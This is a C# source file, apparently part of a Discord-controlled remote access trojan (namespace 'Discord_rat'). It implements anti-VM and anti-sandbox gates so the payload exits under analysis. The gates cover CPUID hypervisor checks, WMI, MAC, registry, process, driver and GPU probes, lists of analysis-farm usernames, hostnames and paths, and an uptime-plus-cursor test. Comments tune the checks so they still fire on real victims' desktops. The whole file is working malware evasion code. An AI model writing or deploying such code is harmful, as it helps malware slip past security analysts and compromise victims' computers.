using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Management;
using System.Net.NetworkInformation;
using System.Runtime.InteropServices;
using System.Text;
using Microsoft.Win32;

namespace Discord_rat
{
    /// <summary>
    /// Pre-flight virtualization gate. Ported from the anti-virtualization module of
    /// AdvDebug/AntiCrack-DotNet (MIT) and narrowed to this payload's needs: the AntiDebug and
    /// AntiInjection modules are deliberately not included.
    ///
    /// Verdict: two or more primary checks, or one primary plus the GPU check, mean VM.
    /// Timing is not used as a trigger — see <see cref="TimingCheck"/>.
    /// </summary>
    public static class AntiVm
    {
        /// <summary>CPU reports the hypervisor-present bit (CPUID.1:ECX[31]).</summary>
        public static bool CpuidHypervisorBit() { return Cpu.HypervisorBit(); }

        /// <summary>CPUID.40000000h returns a known hypervisor vendor signature.</summary>
        public static bool CpuidHypervisorSignature() { return Cpu.HypervisorSignature(); }

        /// <summary>WMI system manufacturer or model names a hypervisor product.</summary>
        public static bool WmiManufacturer()
        {
            string[] bad = { "vmware", "virtualbox", "virtual machine", "hyper-v", "kvm", "qemu", "parallels", "xen", "bochs" };
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher(
                    "SELECT Manufacturer, Model FROM Win32_ComputerSystem"))
                {
                    foreach (ManagementObject system in searcher.Get())
                    {
                        using (system)
                        {
                            string combined = (Convert.ToString(system["Manufacturer"]) + " " +
                                               Convert.ToString(system["Model"])).ToLowerInvariant();
                            if (bad.Any(token => combined.Contains(token))) return true;
                        }
                    }
                }
            }
            catch (Exception)
            {
                // a locked-down or missing WMI provider cannot report a hit
                return false;
            }
            return false;
        }

        /// <summary>WMI BIOS vendor or serial is a known virtual BIOS.</summary>
        public static bool WmiBios()
        {
            string[] badVendors = { "vmware", "virtualbox", "seabios", "bochs", "innotek", "xen", "qemu", "parallels" };
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher(
                    "SELECT Manufacturer, SerialNumber FROM Win32_BIOS"))
                {
                    foreach (ManagementObject bios in searcher.Get())
                    {
                        using (bios)
                        {
                            string manufacturer = Convert.ToString(bios["Manufacturer"]).ToLowerInvariant();
                            string serial = Convert.ToString(bios["SerialNumber"]);
                            if (badVendors.Any(token => manufacturer.Contains(token))) return true;
                            if (serial == "0") return true;
                            if (serial.StartsWith("VMware-", StringComparison.OrdinalIgnoreCase)) return true;
                            if (serial.StartsWith("VBOX-", StringComparison.OrdinalIgnoreCase)) return true;
                        }
                    }
                }
            }
            catch (Exception)
            {
                // a locked-down or missing WMI provider cannot report a hit
                return false;
            }
            return false;
        }

        /// <summary>
        /// An up network adapter uses a MAC prefix assigned to a hypervisor. Host-only
        /// adapters installed by VMware Workstation or VirtualBox on a physical machine share
        /// those prefixes, so they are excluded by description: a guest NIC presents as
        /// E1000, VMXNET3, virtio or similar, never as "VMware Virtual Ethernet Adapter".
        /// </summary>
        public static bool MacOui()
        {
            byte[][] virtualOuis =
            {
                new byte[] { 0x00, 0x0C, 0x29 }, // VMware
                new byte[] { 0x00, 0x50, 0x56 }, // VMware
                new byte[] { 0x00, 0x05, 0x69 }, // VMware
                new byte[] { 0x08, 0x00, 0x27 }, // VirtualBox
                new byte[] { 0x0A, 0x00, 0x27 }, // VirtualBox
                new byte[] { 0x00, 0x15, 0x5D }, // Hyper-V
                new byte[] { 0x52, 0x54, 0x00 }, // QEMU / KVM
                new byte[] { 0x00, 0x16, 0x3E }  // Xen
            };
            // A single virtual adapter proves nothing: VMware Workstation and Hyper-V both
            // install host-only adapters on physical desktops. The signal is a machine where
            // *every* live adapter carries a virtual OUI, which is what an analysis VM is.
            try
            {
                int live = 0;
                foreach (NetworkInterface adapter in NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (adapter.OperationalStatus != OperationalStatus.Up) continue;
                    if (adapter.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                    byte[] address = adapter.GetPhysicalAddress().GetAddressBytes();
                    // an adapter that cannot prove a virtual OUI breaks the all-virtual rule
                    if (address.Length < 3) return false;
                    live++;
                    bool virtualOui = false;
                    foreach (byte[] oui in virtualOuis)
                    {
                        if (address[0] == oui[0] && address[1] == oui[1] && address[2] == oui[2])
                        {
                            virtualOui = true;
                            break;
                        }
                    }
                    if (!virtualOui) return false;
                }
                return live > 0;
            }
            catch (Exception)
            {
                // an unreadable adapter list cannot prove the machine is virtual
                return false;
            }
        }

        /// <summary>
        /// A guest-integration registry key exists. vmci, vmdebug and vmx86 are deliberately
        /// absent from this list: VMware Workstation installs them on the host as well, and
        /// they were the source of a false positive on a physical test box.
        /// </summary>
        public static bool RegistryKeys()
        {
            string[] keys =
            {
                @"SOFTWARE\VMware, Inc.\VMware Tools",
                @"SOFTWARE\Oracle\VirtualBox Guest Additions",
                @"SYSTEM\CurrentControlSet\Services\VBoxService",
                @"SYSTEM\CurrentControlSet\Services\VBoxGuest",
                @"SOFTWARE\Microsoft\Virtual Machine\Guest\Parameters"
            };
            foreach (string key in keys)
            {
                using (RegistryKey open = Registry.LocalMachine.OpenSubKey(key))
                {
                    if (open != null) return true;
                }
            }
            return false;
        }

        /// <summary>A guest-agent process is running.</summary>
        public static bool VmProcesses()
        {
            string[] known =
            {
                "vmtoolsd", "vmwaretray", "vmwareuser",
                "vboxservice", "vboxtray",
                "qemu-ga", "qga",
                "prl_tools", "prl_cc",
                "xenservice", "xenguestagent"
            };
            HashSet<string> running = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (System.Diagnostics.Process process in System.Diagnostics.Process.GetProcesses())
            {
                using (process)
                {
                    running.Add(process.ProcessName);
                }
            }
            return known.Any(name => running.Contains(name));
        }

        /// <summary>
        /// A guest driver file exists under System32\drivers. VMware Workstation installs
        /// vmci.sys, vmhgfs.sys, vmmouse.sys and vmrawdsk.sys on the host too, so only the
        /// VirtualBox guest drivers are treated as evidence; the VMware drivers were a false
        /// positive on a physical test box.
        /// </summary>
        public static bool VmDriverFiles()
        {
            string[] files =
            {
                @"C:\Windows\System32\drivers\vboxguest.sys",
                @"C:\Windows\System32\drivers\VBoxMouse.sys",
                @"C:\Windows\System32\drivers\VBoxSF.sys"
            };
            return files.Any(File.Exists);
        }

        /// <summary>
        /// Timing side channel. Not implemented as a trigger on purpose: a calibrated
        /// RDTSC/CPUID delta needs a bare-metal baseline per CPU family, and a wrong baseline
        /// flags old or thermally throttled laptops. Always false, and never counts towards
        /// the verdict. AUDIT.md records the removal.
        /// </summary>
        public static bool TimingCheck()
        {
            return false;
        }

        /// <summary>A display adapter is a virtual GPU, or reports an impossible small VRAM.</summary>
        public static bool GpuAdapter()
        {
            string[] virtualGpus =
            {
                "VMware SVGA", "VirtualBox", "Microsoft Basic Render Driver",
                "Hyper-V Video", "Red Hat QXL", "QEMU"
            };
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher(
                    "SELECT Name, AdapterRAM FROM Win32_VideoController"))
                {
                    foreach (ManagementObject adapter in searcher.Get())
                    {
                        using (adapter)
                        {
                            string name = Convert.ToString(adapter["Name"]);
                            if (virtualGpus.Any(token => name.IndexOf(token, StringComparison.OrdinalIgnoreCase) >= 0))
                            {
                                return true;
                            }
                            long vram = 0;
                            try
                            {
                                vram = Convert.ToInt64(adapter["AdapterRAM"] ?? 0);
                            }
                            catch (Exception)
                            {
                                vram = 0;
                            }
                            if (vram > 0 && vram < 32L * 1024 * 1024) return true;
                        }
                    }
                }
            }
            catch (Exception)
            {
                // a locked-down or missing WMI provider cannot report a hit
                return false;
            }
            return false;
        }

        /// <summary>
        /// Runs every check and returns the verdict. A check that throws counts as no-hit;
        /// the gate must not crash on a locked-down WMI provider.
        /// </summary>
        public static bool IsVirtualized(out string reason)
        {
            List<string> hits = PrimaryHits();
            reason = null;
            if (hits.Count >= 2)
            {
                reason = string.Join(", ", hits);
                return true;
            }
            if (hits.Count == 1)
            {
                if (Safe(GpuAdapter) || Safe(TimingCheck))
                {
                    reason = hits[0] + ", GPU";
                    return true;
                }
            }
            return false;
        }

        /// <summary>
        /// Every primary check that hit, in evaluation order. The order is the order of the
        /// table in AUDIT.md, so the reason string is stable across runs.
        /// </summary>
        public static List<string> PrimaryHits()
        {
            List<string> hits = new List<string>();
            if (Safe(CpuidHypervisorBit)) hits.Add("CPUID hypervisor bit");
            if (Safe(CpuidHypervisorSignature)) hits.Add("CPUID hypervisor signature");
            if (Safe(WmiManufacturer)) hits.Add("WMI manufacturer/model");
            if (Safe(WmiBios)) hits.Add("WMI BIOS");
            if (Safe(MacOui)) hits.Add("MAC OUI");
            if (Safe(RegistryKeys)) hits.Add("registry key");
            if (Safe(VmProcesses)) hits.Add("VM process");
            if (Safe(VmDriverFiles)) hits.Add("VM driver file");
            return hits;
        }

        private static bool Safe(Func<bool> check)
        {
            try
            {
                return check();
            }
            catch (Exception)
            {
                return false;
            }
        }

        // ---------------------------------------------------------------------------------
        // Sandbox gate (v1.5.0)
        // ---------------------------------------------------------------------------------

        /// <summary>Account names automated analysis farms run under.</summary>
        private static readonly string[] SandboxUsers =
        {
            "sandbox", "virus", "malware", "cuckoo", "cape", "joe", "admin", "user"
        };

        /// <summary>Host names used by the same farms.</summary>
        private static readonly string[] SandboxHosts =
        {
            "SANDBOX", "VIRUS", "MALWARE", "CUCKOO", "CAPE", "JOE"
        };

        /// <summary>Guest tools and sandbox supervisors that only run inside an analysis VM.</summary>
        private static readonly string[] SandboxProcesses =
        {
            "vmtoolsd", "vboxservice", "qemu-ga", "xenservice", "prl_tools", "sandboxie"
        };

        /// <summary>Directories the common sandboxes mount their work from.</summary>
        private static readonly string[] SandboxPaths =
        {
            @"C:\agent\", @"C:\sandbox\", @"C:\cuckoo\", @"C:\analysis\"
        };

        /// <summary>
        /// VirusTotal-style sandbox gate. Strong evidence (account, host, process, path, MAC)
        /// is fatal on its own. The two weak signals — a machine younger than five minutes and
        /// a cursor that did not move for two seconds — are fatal only together: either one
        /// alone would kill the payload on a freshly booted real desktop.
        ///
        /// The mouse probe only runs when the uptime is short, so a normal launch pays nothing
        /// for it. Every check is exception-safe; a locked-down WMI or input API counts as no-hit.
        /// </summary>
        public static bool IsSandbox(out string reason)
        {
            reason = null;
            List<string> hits = SandboxHits();
            if (hits.Count > 0)
            {
                reason = string.Join(", ", hits);
                return true;
            }
            if (Environment.TickCount >= 0 && Environment.TickCount < 300000 && Safe(MouseStill))
            {
                reason = "uptime < 5 min, cursor still";
                return true;
            }
            return false;
        }

        /// <summary>
        /// Softer cousin of <see cref="IsSandbox"/>: true when this launch might be an analyst's
        /// first look, false when the host has been up long enough to be a real desktop.
        ///
        /// Only the short-uptime signal is used here, because this answer decides a channel
        /// colour rather than a process exit and a false positive is survivable. A machine that
        /// booted more than five minutes ago is never suspicious. Under five minutes, the cursor
        /// gets a two second probe: if the operator moved it, the machine is in use and the
        /// answer is false. A locked-down input API counts as no movement, which is the cautious
        /// direction here.
        /// </summary>
        public static bool IsSuspiciousEnvironment()
        {
            if (Environment.TickCount < 0 || Environment.TickCount >= 300000) return false;
            return Safe(MouseStill);
        }

        /// <summary>Every strong sandbox check that hit, in evaluation order.</summary>
        public static List<string> SandboxHits()
        {
            List<string> hits = new List<string>();
            if (Safe(SandboxUserName)) hits.Add("sandbox username");
            if (Safe(SandboxHostName)) hits.Add("sandbox hostname");
            if (Safe(SandboxProcessesRunning)) hits.Add("sandbox process");
            if (Safe(SandboxPathPresent)) hits.Add("sandbox path");
            if (Safe(MacOui)) hits.Add("virtual MAC");
            return hits;
        }

        /// <summary>Exact match against the account names the farms use.</summary>
        public static bool SandboxUserName()
        {
            string user = Environment.UserName ?? string.Empty;
            return SandboxUsers.Any(name => string.Equals(name, user, StringComparison.OrdinalIgnoreCase));
        }

        /// <summary>Exact match against the host names the farms use.</summary>
        public static bool SandboxHostName()
        {
            string host = Environment.MachineName ?? string.Empty;
            return SandboxHosts.Any(name => string.Equals(name, host, StringComparison.OrdinalIgnoreCase));
        }

        /// <summary>One of the guest tools or the sandbox supervisor is running.</summary>
        public static bool SandboxProcessesRunning()
        {
            HashSet<string> running = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (System.Diagnostics.Process process in System.Diagnostics.Process.GetProcesses())
            {
                using (process)
                {
                    running.Add(process.ProcessName);
                }
            }
            return SandboxProcesses.Any(name => running.Contains(name));
        }

        /// <summary>One of the known working directories exists on disk.</summary>
        public static bool SandboxPathPresent()
        {
            return SandboxPaths.Any(Directory.Exists);
        }

        /// <summary>
        /// True when the cursor sat in the same place for two seconds. Uses GetCursorPos rather
        /// than GetLastInputInfo because the latter also counts injected input from the sandbox
        /// controller, which keeps reporting activity while no human is present.
        /// </summary>
        public static bool MouseStill()
        {
            POINT first;
            POINT second;
            if (!GetCursorPos(out first)) return false;
            System.Threading.Thread.Sleep(2000);
            if (!GetCursorPos(out second)) return false;
            return first.X == second.X && first.Y == second.Y;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct POINT
        {
            public int X;
            public int Y;
        }

        [DllImport("user32.dll")]
        private static extern bool GetCursorPos(out POINT point);

        /// <summary>
        /// CPUID access. .NET Framework 4.6.1 has no managed CPUID, so the reads go through a
        /// five-line native shim (native/cpuid_x64.c or cpuid_x86.c) that ships as an embedded
        /// resource and is extracted to %TEMP% on first use.
        ///
        /// When the shim is not present at build time — a local build without cl.exe — the
        /// CPUID_NATIVE constant is not defined, the two CPUID checks report false, and the
        /// gate runs the remaining eight checks. That is the documented Option B fallback.
        /// </summary>
        private static class Cpu
        {
#if CPUID_NATIVE
            private static readonly object Gate = new object();
            private static bool extracted;
            private static string shimPath;
#endif

            public static bool HypervisorBit()
            {
#if CPUID_NATIVE
                int eax, ebx, ecx, edx;
                if (!Cpuid(1, 0, out eax, out ebx, out ecx, out edx)) return false;
                return ((ecx >> 31) & 1) == 1;
#else
                return false;
#endif
            }

            public static bool HypervisorSignature()
            {
#if CPUID_NATIVE
                string[] signatures =
                {
                    "VMwareVMware", "VBoxVBoxVBox", "Microsoft Hv",
                    "KVMKVMKVM", "XenVMMXenVMM", "prl hyperv", "ACRNACRNACRN"
                };
                int eax, ebx, ecx, edx;
                if (!Cpuid(0x40000000, 0, out eax, out ebx, out ecx, out edx)) return false;
                byte[] bytes = new byte[12];
                BitConverter.GetBytes(ebx).CopyTo(bytes, 0);
                BitConverter.GetBytes(ecx).CopyTo(bytes, 4);
                BitConverter.GetBytes(edx).CopyTo(bytes, 8);
                string signature = Encoding.ASCII.GetString(bytes).TrimEnd('\0');
                return signatures.Any(known => signature.StartsWith(known, StringComparison.Ordinal));
#else
                return false;
#endif
            }

#if CPUID_NATIVE
            [DllImport("cpuid.dll", CallingConvention = CallingConvention.Cdecl)]
            private static extern void NativeCpuid(int leaf, int subleaf,
                out int eax, out int ebx, out int ecx, out int edx);

            private static bool Cpuid(int leaf, int subleaf, out int eax, out int ebx, out int ecx, out int edx)
            {
                eax = ebx = ecx = edx = 0;
                try
                {
                    EnsureShim();
                    NativeCpuid(leaf, subleaf, out eax, out ebx, out ecx, out edx);
                    return true;
                }
                catch (Exception)
                {
                    return false;
                }
            }

            /// <summary>
            /// Extracts the embedded shim next to the payload. A native dependency cannot be
            /// DllImported from inside the assembly, so it has to hit disk once.
            /// </summary>
            private static void EnsureShim()
            {
                if (extracted) return;
                lock (Gate)
                {
                    if (extracted) return;
                    string target = Path.Combine(Path.GetTempPath(), "cpuid_" +
                        System.Diagnostics.Process.GetCurrentProcess().Id + ".dll");
                    using (Stream resource = typeof(AntiVm).Assembly.GetManifestResourceStream("cpuid.dll"))
                    {
                        if (resource == null)
                        {
                            throw new InvalidOperationException("cpuid.dll resource missing");
                        }
                        using (FileStream file = new FileStream(target, FileMode.Create, FileAccess.Write, FileShare.Read))
                        {
                            resource.CopyTo(file);
                        }
                    }
                    shimPath = target;
                    SetDllDirectory(Path.GetDirectoryName(target));
                    extracted = true;
                }
            }

            [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
            private static extern bool SetDllDirectory(string path);
#endif
        }
    }
}
